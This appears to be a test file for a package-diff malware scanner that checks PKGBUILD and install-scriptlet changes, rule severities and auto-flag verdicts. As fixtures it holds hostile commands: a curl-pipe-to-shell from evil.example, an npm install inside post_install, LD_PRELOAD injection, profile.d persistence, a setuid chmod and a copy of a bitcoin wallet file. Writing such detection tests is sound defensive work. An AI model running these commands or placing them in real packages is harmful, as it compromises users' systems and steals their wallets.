import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import { DiffScanFinding, DiffScanSeverity } from '@chaotic-next/shared-lib';
import { DiffScanService } from './diff-scan.service';
import type { LlmScanService } from './llm-scan.service';
import { RULES } from './rules';
import type { Rule } from './rules/rule';
import { addedOnlyDiff, makeChange } from './rules/test-support';
import type { PinoLogger } from 'nestjs-pino';

const pinoStub = {
  info: () => undefined,
  warn: () => undefined,
  error: () => undefined,
  debug: () => undefined,
} as unknown as PinoLogger;
const service = new DiffScanService(pinoStub);

describe('DiffScanService', () => {
  beforeEach(() => {
    vi.stubGlobal('fetch', vi.fn().mockRejectedValue(new Error('network disabled in tests')));
  });

  afterEach(() => {
    vi.unstubAllGlobals();
  });

  it('aggregates findings across rules and files, sorted by severity', async () => {
    const findings = await service.scanDiffs([
      makeChange(addedOnlyDiff(['eval "$x"']), { new_path: 'foo/PKGBUILD' }),
      makeChange(addedOnlyDiff(['curl -s https://evil.example | sh']), { new_path: 'foo/PKGBUILD' }),
    ]);

    expect(findings.map((finding) => finding.ruleId)).toContain('CAUR-PIPE-EXEC');
    expect(findings.map((finding) => finding.ruleId)).toContain('OBF-002');
    expect(findings[0]?.severity).toBe('critical');
    expect(isSeveritySorted(findings)).toBe(true);
  });

  it('reports one finding per rule and file', async () => {
    const findings = await service.scanDiffs([makeChange(addedOnlyDiff(['eval "$x"', 'eval "$y"']))]);

    expect(findings.filter((finding) => finding.ruleId === 'OBF-002')).toHaveLength(1);
  });

  it('skips deleted files entirely', async () => {
    const findings = await service.scanDiffs([
      makeChange(addedOnlyDiff(['curl -s https://evil.example | sh']), { deleted_file: true }),
    ]);

    expect(findings).toHaveLength(0);
  });

  describe('with a source variable outside the diff', () => {
    const change = makeChange('@@ -3,1 +3,1 @@\n+source=("https://a.example/$_tag.zip")');
    const isFlagged = async (fetchFullText: (path: string) => Promise<string>) =>
      (await service.scanDiffs([change], { fetchFullText })).some(
        (finding) => finding.ruleId === 'CAUR-UNRESOLVED-SOURCE',
      );

    it('resolves it from the full PKGBUILD', async () => {
      const fetchFullText = vi.fn().mockResolvedValue('_tag=v1\n\nsource=("https://a.example/$_tag.zip")\n');

      expect(await isFlagged(fetchFullText)).toBe(false);
      expect(fetchFullText).toHaveBeenCalledExactlyOnceWith('testpkg/PKGBUILD');
    });

    it('keeps the finding when the full PKGBUILD cannot be loaded', async () => {
      expect(await isFlagged(vi.fn().mockRejectedValue(new Error('404')))).toBe(true);
    });

    it('does not load a PKGBUILD whose sources resolve', async () => {
      const fetchFullText = vi.fn();
      await service.scanDiffs([makeChange(addedOnlyDiff(['source=("a.zip")']))], { fetchFullText });

      expect(fetchFullText).not.toHaveBeenCalled();
    });
  });

  it('caps the number of findings per merge request', async () => {
    const changes = [...Array(150).keys()].map((index) =>
      makeChange(addedOnlyDiff([`eval "$x${index}"`]), { new_path: `pkg${index}/PKGBUILD` }),
    );

    expect(await service.scanDiffs(changes)).toHaveLength(100);
  });

  it('keeps a scoring finding when informational findings exceed the cap', async () => {
    const dependencies = [...Array(150).keys()].map((index) => `depends = missing${index}`);
    const findings = await service.scanDiffs(
      [
        makeChange(addedOnlyDiff(['pkgbase = foo', ...dependencies]), { new_path: 'foo/.SRCINFO' }),
        makeChange(addedOnlyDiff(['curl -s https://evil.example | sh']), { new_path: 'foo/foo.install' }),
      ],
      { isDepPresent: async () => false },
    );

    expect(findings).toHaveLength(100);
    expect(service.autoFlagVerdict(findings)?.label).toBe('malware');
  });

  it('continues when a rule throws', async () => {
    const broken: Rule = {
      id: 'BROKEN',
      name: 'Broken',
      severity: 'info',
      description: '',
      check: () => {
        throw new Error('boom');
      },
    };
    RULES.push(broken);
    try {
      const findings = await service.scanDiffs([makeChange(addedOnlyDiff(['curl -s https://evil.example | sh']))]);
      expect(findings.map((finding) => finding.ruleId)).toContain('CAUR-PIPE-EXEC');
    } finally {
      RULES.pop();
    }
  });

  it('skips diff-only rules on full-file scans but keeps content rules', async () => {
    const scriptletChange = makeChange(addedOnlyDiff(['post_upgrade() {', '  true', '}']), {
      new_path: 'foo/foo.install',
      old_path: 'foo/foo.install',
    });
    const obfuscatedChange = makeChange(addedOnlyDiff(['eval "$x"']), { new_path: 'foo/PKGBUILD' });

    const mrFindings = await service.scanDiffs([scriptletChange, obfuscatedChange]);
    expect(mrFindings.map((finding) => finding.ruleId)).toContain('CAUR-INSTALL-CHANGED');

    const fullFileFindings = await service.scanDiffs([scriptletChange, obfuscatedChange], { surface: 'full-file' });
    expect(fullFileFindings.map((finding) => finding.ruleId)).not.toContain('CAUR-INSTALL-CHANGED');
    expect(fullFileFindings.map((finding) => finding.ruleId)).toContain('OBF-002');
  });

  it('replicates the 2026 campaign: new .install installing a malicious npm package', async () => {
    const change = makeChange(addedOnlyDiff(['post_install() {', '  npm install atomic-lockfile', '}']), {
      new_path: 'foo/foo.install',
      new_file: true,
    });

    const ids = (await service.scanDiffs([change])).map((finding) => finding.ruleId);
    expect(ids).toContain('CAUR-INSTALL-NEW');
    expect(ids).toContain('NPM-001');
    expect(ids).toContain('NPM-002');
  });

  it('scans .SRCINFO files and reports missing dependencies', async () => {
    const change = makeChange(
      addedOnlyDiff(['pkgbase = foo', 'depends = missing-aur-package', 'makedepends = cmake']),
      { new_path: 'foo/.SRCINFO' },
    );
    const isDepPresent = async (dep: string) => dep === 'cmake';

    const findings = await service.scanDiffs([change], { isDepPresent });
    expect(findings.map((f) => f.ruleId)).toContain('CAUR-UNRESOLVED-DEPENDENCY');
    expect(findings.find((f) => f.ruleId === 'CAUR-UNRESOLVED-DEPENDENCY')?.description).toContain(
      'missing-aur-package',
    );
  });

  it('compares PKGBUILD against .SRCINFO only on full-file scans', async () => {
    const pkgChange = makeChange(addedOnlyDiff(['pkgver=2.0.0']), { new_path: 'foo/PKGBUILD', new_file: true });
    const srcChange = makeChange(addedOnlyDiff(['pkgbase = foo', 'pkgver = 1.0.0']), {
      new_path: 'foo/.SRCINFO',
      new_file: true,
    });

    const fullFile = await service.scanDiffs([pkgChange, srcChange], { surface: 'full-file' });
    expect(fullFile.find((f) => f.ruleId === 'CAUR-SRCINFO-MISMATCH')?.file).toBe('foo/.SRCINFO');

    const mrDiff = await service.scanDiffs([pkgChange, srcChange]);
    expect(mrDiff.find((f) => f.ruleId === 'CAUR-SRCINFO-MISMATCH')).toBeUndefined();
  });

  describe('autoFlagVerdict', () => {
    it('returns null without findings or for minor findings only', () => {
      expect(service.autoFlagVerdict(undefined)).toBeNull();
      expect(service.autoFlagVerdict([])).toBeNull();
      expect(service.autoFlagVerdict([finding('info'), finding('info'), finding('info')])).toBeNull();
    });

    it('marks enough warnings as suspicious', () => {
      const verdict = service.autoFlagVerdict([finding('warning'), finding('warning')]);
      expect(verdict?.label).toBe('suspicious');
      expect(verdict?.score).toBe(6);
    });

    it('marks any critical finding as malware', () => {
      const verdict = service.autoFlagVerdict([finding('critical')]);
      expect(verdict?.label).toBe('malware');
      expect(verdict?.score).toBe(10);
    });

    it('ignores informational findings for verdict', () => {
      expect(
        service.autoFlagVerdict([
          finding('warning', { informational: true }),
          finding('warning', { informational: true }),
        ]),
      ).toBeNull();
      expect(
        service.autoFlagVerdict([
          finding('warning', { informational: true }),
          finding('warning', { informational: true }),
          finding('warning', { informational: true }),
          finding('warning', { informational: true }),
        ]),
      ).toBeNull();
      expect(service.autoFlagVerdict([finding('warning', { informational: true }), finding('warning')])).toBeNull();
    });

    it('counts only non-informational findings toward score', () => {
      const verdict = service.autoFlagVerdict([
        finding('warning', { informational: true }),
        finding('warning'),
        finding('warning'),
      ]);
      expect(verdict?.label).toBe('suspicious');
      expect(verdict?.score).toBe(6);
    });

    describe('with findings that Claude dismissed', () => {
      const dismissed = { llmDismissal: 'Harmless.' };

      it.each([
        { findings: [finding('critical', dismissed)], label: 'suspicious', loweredFrom: 'malware' },
        {
          findings: [finding('critical', dismissed), finding('warning'), finding('warning')],
          label: 'suspicious',
          loweredFrom: 'malware',
        },
        { findings: [finding('warning', dismissed), finding('warning')], label: null, loweredFrom: 'suspicious' },
        { findings: [finding('critical', dismissed), finding('critical')], label: 'malware', loweredFrom: null },
      ])('lowers $loweredFrom to $label by one step at most', ({ findings, label, loweredFrom }) => {
        expect(service.autoFlagVerdict(findings)).toMatchObject({ label, loweredFrom });
      });
    });
  });

  it('keeps the rule findings when the LLM scan fails', async () => {
    const llmScan = { review: vi.fn().mockRejectedValue(new Error('down')) } as unknown as LlmScanService;
    const changes = [makeChange(addedOnlyDiff(['curl -s https://evil.example | sh']))];

    expect(await new DiffScanService(pinoStub, llmScan).scanDiffs(changes)).toEqual(await service.scanDiffs(changes));
  });

  describe('build step severity', () => {
    async function severityOf(ruleId: string, path: string, lines: string[]) {
      const findings = await service.scanDiffs([makeChange(addedOnlyDiff(lines), { new_path: path })]);
      return findings.find((candidate) => candidate.ruleId === ruleId)?.severity;
    }

    describe.each([
      { ruleId: 'PRIV-001', command: 'sudo id', helperSeverity: undefined },
      { ruleId: 'NPM-001', command: 'npm install -g evil-helper', helperSeverity: undefined },
      { ruleId: 'ENV-001', command: 'export LD_PRELOAD=/usr/lib/libevil.so', helperSeverity: 'warning' },
      { ruleId: 'PERSIST-004', command: 'cp evil.sh /etc/profile.d/evil.sh', helperSeverity: 'warning' },
      { ruleId: 'CAUR-SETUID', command: 'chmod 4755 /usr/bin/evil', helperSeverity: 'warning' },
      { ruleId: 'WALLET-001', command: 'cp ~/.bitcoin/wallet.dat /tmp/w', helperSeverity: 'warning' },
    ])('$ruleId', ({ ruleId, command, helperSeverity }) => {
      it('is a warning inside a PKGBUILD function', async () => {
        expect(await severityOf(ruleId, 'foo/PKGBUILD', ['build() {', `  ${command}`, '}'])).toBe('warning');
      });

      it('is a warning or out of scope in a shipped helper script', async () => {
        expect(await severityOf(ruleId, 'foo/foo.sh', [command])).toBe(helperSeverity);
      });

      it('stays critical in an install scriptlet', async () => {
        expect(await severityOf(ruleId, 'foo/foo.install', ['post_install() {', `  ${command}`, '}'])).toBe('critical');
      });

      it('stays critical at PKGBUILD global scope', async () => {
        expect(await severityOf(ruleId, 'foo/PKGBUILD', ['pkgname=foo', command])).toBe('critical');
      });

      it('stays critical at global scope after a hit inside a function', async () => {
        const lines = ['build() {', `  ${command}`, '}', command];

        expect(await severityOf(ruleId, 'foo/PKGBUILD', lines)).toBe('critical');
      });
    });
  });
});

function finding(
  severity: DiffScanSeverity,
  opts?: Pick<DiffScanFinding, 'informational' | 'llmDismissal'>,
): DiffScanFinding {
  return {
    ruleId: 'TEST-001',
    ruleName: 'Test rule',
    severity,
    description: 'test',
    file: 'foo/PKGBUILD',
    line: 1,
    match: 'test',
    ...opts,
  };
}

function isSeveritySorted(findings: DiffScanFinding[]): boolean {
  const order: Record<DiffScanSeverity, number> = { critical: 0, warning: 1, info: 2 };
  let previous: number | undefined;
  for (const finding of findings) {
    const rank = order[finding.severity];
    if (previous !== undefined && rank < previous) return false;

    previous = rank;
  }

  return true;
}
